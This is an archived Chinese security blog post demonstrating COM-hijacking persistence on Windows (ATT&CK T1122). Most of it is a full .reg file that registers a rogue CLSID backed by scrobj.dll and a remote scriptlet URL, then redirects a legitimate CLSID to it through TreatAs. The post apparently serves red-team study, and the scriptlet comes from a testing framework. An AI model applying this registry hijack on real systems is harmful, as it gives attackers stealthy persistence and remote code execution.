---
title: winlogon_regedit
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/winlogon-regedit.html
published_at: '2018-02-12'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- windows
- ATT&CK
summary: 视频演示： 123456Microsoft组件对象模型（COM）是Windows内的一个系统，用于通过操作系统实现软件组件之间的交互。1攻击者可以使用这个系统插入恶意代码，通过劫持COM引用和关系来代替合法的软件来执行持久化。劫持COM对象需要在Windows注册表中进行更改，以将引用替换为可能导致该组件在执行时无法工...
license: 版权归原作者所有
content_hash: sha256:ee006944c43a9dd10ed9d26159477de7a51961044575341c91439b5146908a58
---

> **原文标题**：winlogon_regedit
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/winlogon-regedit.html>
> **发布日期**：2018-02-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频演示：

```stylus
Microsoft组件对象模型（COM）是Windows内的一个系统，用于通过操作系统实现软件组件之间的交互。
1攻击者可以使用这个系统插入恶意代码，通过劫持COM引用和关系来代替合法的软件来执行持久化。
劫持COM对象需要在Windows注册表中进行更改，以将引用替换为可能导致该组件在执行时无法工作
的合法系统组件。当系统组件通过正常的系统操作执行时，攻击者的代码将被执行。2 攻击者很可能劫
持足够频繁使用的对象来保持一致的持久性水平，但不可能在系统内破坏明显的功能，以避免可能导致
检测的系统不稳定。
```

## winlogon.reg

```stylus
Windows Registry Editor Version 5.00
[HKEY_CURRENT_USER\SOFTWARE\Classes\AtomicRedTeam.1.00]
@="AtomicRedTeam"
[HKEY_CURRENT_USER\SOFTWARE\Classes\AtomicRedTeam.1.00\CLSID]
@="{00000001-0000-0000-0000-0000FEEDACDC}"
[HKEY_CURRENT_USER\SOFTWARE\Classes\AtomicRedTeam]
@="AtomicRedTeam"
[HKEY_CURRENT_USER\SOFTWARE\Classes\AtomicRedTeam\CLSID]
@="{00000001-0000-0000-0000-0000FEEDACDC}"
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}]
@="AtomicRedTeam"
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\InprocServer32]
@="C:\\WINDOWS\\system32\\scrobj.dll"
"ThreadingModel"="Apartment"
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ProgID]
@="AtomicRedTeam.1.00"
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\ScriptletURL]
@="https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/Windows/Payloads/COMHijackScripts/AtomicRedTeam.sct"
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{00000001-0000-0000-0000-0000FEEDACDC}\VersionIndependentProgID]
@="AtomicRedTeam"
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{06DA0625-9701-43DA-BFD7-FBEEA2180A1E}]
[HKEY_CURRENT_USER\SOFTWARE\Classes\CLSID\{06DA0625-9701-43DA-BFD7-FBEEA2180A1E}\TreatAs]
@="{00000001-0000-0000-0000-0000FEEDACDC}"
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1518437671161.jpg)

<https://twitter.com/subTee/status/962767403464577024>
<https://attack.mitre.org/wiki/Technique/T1122>
<https://gist.github.com/anonymous/3929d9df4035abec725bcdc36659fce5>
